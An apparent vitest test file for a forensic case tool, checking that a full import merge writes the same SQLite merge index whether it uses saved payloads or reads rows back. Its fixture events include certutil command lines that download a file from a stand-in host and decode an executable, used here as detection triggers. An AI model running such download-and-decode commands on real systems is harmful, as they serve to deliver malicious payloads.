// #3676: after the importer merge's full save, the index pass reads every row back from the
// payload text the save already made, instead of serialising the timeline a second time. The merge
// index it writes must be exactly the one readBack wrote: the same rows, keys, flags and clean
// marks, and the same stamp and stability flag. Two cases take the same imports, one through a store
// that returns the payloads and one through a store that does not (the readBack path).
import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CaseStore } from "../../src/storage/caseStore.js";
import { StateStore, storedForm } from "../../src/analysis/stateStore.js";
import { deltaSchema, type AnalysisDelta } from "../../src/analysis/responseSchema.js";
import { mergeDelta, type WindowContext } from "../../src/analysis/stateMerge.js";
import { mergeIntoCase } from "../../src/analysis/caseMerge.js";
import { loadDatabaseSync } from "../../src/analysis/sqliteRuntime.js";
import { emptyState, type ForensicEvent } from "../../src/analysis/stateTypes.js";

let root: string;
let store: StateStore;

beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), "dfir-merge-payloads-"));
  const cases = new CaseStore(root);
  for (const caseId of ["payloads", "readback"])
    await cases.createCase({ caseId, name: caseId, investigator: "i", aiProvider: null });
  store = new StateStore(cases);
});
afterEach(async () => {
  await rm(root, { recursive: true, force: true });
});

// The same store, without saveFullForMerge: mergeIntoCase falls back to saveFull and readBack.
function withoutPayloads(target: StateStore): StateStore {
  return new Proxy(target, {
    get(t, key) {
      if (key === "saveFullForMerge") return undefined;
      const value = Reflect.get(t, key, t) as unknown;
      return typeof value === "function" ? (value as (...a: unknown[]) => unknown).bind(t) : value;
    },
  });
}

function row(id: string, minute: number, extra: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    id,
    timestamp: `2026-09-30T10:${String(minute).padStart(2, "0")}:00.000Z`,
    description: `logon of user${minute % 3} on WS-${minute % 2}`,
    severity: "Medium",
    mitreTechniques: [],
    relatedFindingIds: [],
    sourceScreenshots: [],
    asset: `WS-${minute % 2}`,
    user: `user${minute % 3}`,
    sources: ["SIEM import"],
    ...extra,
  };
}

function delta(events: Record<string, unknown>[]): AnalysisDelta {
  return deltaSchema.parse({
    findings: [],
    iocs: [],
    mitreTechniques: [],
    forensicEvents: events,
    threadsOpened: [],
    threadsClosed: [],
    timelineNote: `import of ${events.length} event(s)`,
    summary: "",
  });
}

function mergeIndex(caseId: string): unknown {
  const DatabaseSync = loadDatabaseSync();
  const db = new DatabaseSync(store.databasePath(caseId));
  try {
    const rows = db
      .prepare(
        "SELECT e.entity_id, e.ordinal, m.version, m.time_ms, m.year, m.year_inferred, m.flags " +
          "FROM merge_rows m JOIN entities e ON e.row_id = m.row_id ORDER BY e.ordinal",
      )
      .all();
    const keys = db
      .prepare(
        "SELECT e.entity_id, k.key FROM merge_keys k JOIN entities e ON e.row_id = k.row_id " +
          "ORDER BY e.ordinal, k.key",
      )
      .all();
    const meta = db.prepare("SELECT value FROM storage_meta WHERE key='merge_index'").get();
    return { rows, keys, meta };
  } finally {
    db.close();
  }
}

describe("the full merge's index pass reads the saved payloads (#3676)", () => {
  it("writes the same merge index as readBack, import after import", async () => {
    // A certutil command is a correlation trigger: every merge into these cases is a full one.
    const seed = [
      row("trigger", 1, { commandLine: "certutil -urlcache -f http://192.0.2.9/a.txt a.txt" }),
      ...Array.from({ length: 30 }, (_, i) => row(`s${i}`, 2 + i, { srcIp: `10.0.0.${i % 4}` })),
    ];
    for (const caseId of ["payloads", "readback"]) {
      await store.save({ ...emptyState(caseId), forensicTimeline: seed as unknown as ForensicEvent[] });
    }
    const imports = [
      [row("a1", 40), row("a2", 41, { srcIp: "10.0.0.1" })],
      [row("b1", 0), row("b2", 42, { commandLine: "certutil -decode x.b64 x.exe" })],
      [row("c1", 43, { user: "user1" })],
    ];
    let step = 0;
    for (const events of imports) {
      step++;
      const ctx: WindowContext = {
        windowSequence: -1,
        timestamp: `2026-10-01T10:${String(step).padStart(2, "0")}:00.000Z`,
        sourceScreenshots: [`import-${step}.json`],
      };
      const d = delta(events);
      const merge = (s: Parameters<typeof mergeDelta>[0]) => mergeDelta(s, d, ctx);
      const a = await mergeIntoCase(store, "payloads", d, ctx, merge);
      const b = await mergeIntoCase(withoutPayloads(store), "readback", d, ctx, merge);
      expect(a.complete).toBe(true); // the full path, both times
      expect(b.complete).toBe(true);
      const indexA = mergeIndex("payloads");
      expect((indexA as { rows: unknown[] }).rows.length).toBeGreaterThan(0);
      expect(indexA).toEqual(mergeIndex("readback"));
    }
  });

  it("returns each row's payload as the stored form's JSON, in timeline order", async () => {
    const rows = [row("p1", 1), row("p2", 2, { asset: "WS-9" })] as unknown as ForensicEvent[];
    const saved = await store.saveFullForMerge({ ...emptyState("payloads"), forensicTimeline: rows });
    expect(saved.payloads).toEqual(rows.map((e) => JSON.stringify(storedForm(e))));
  });
});
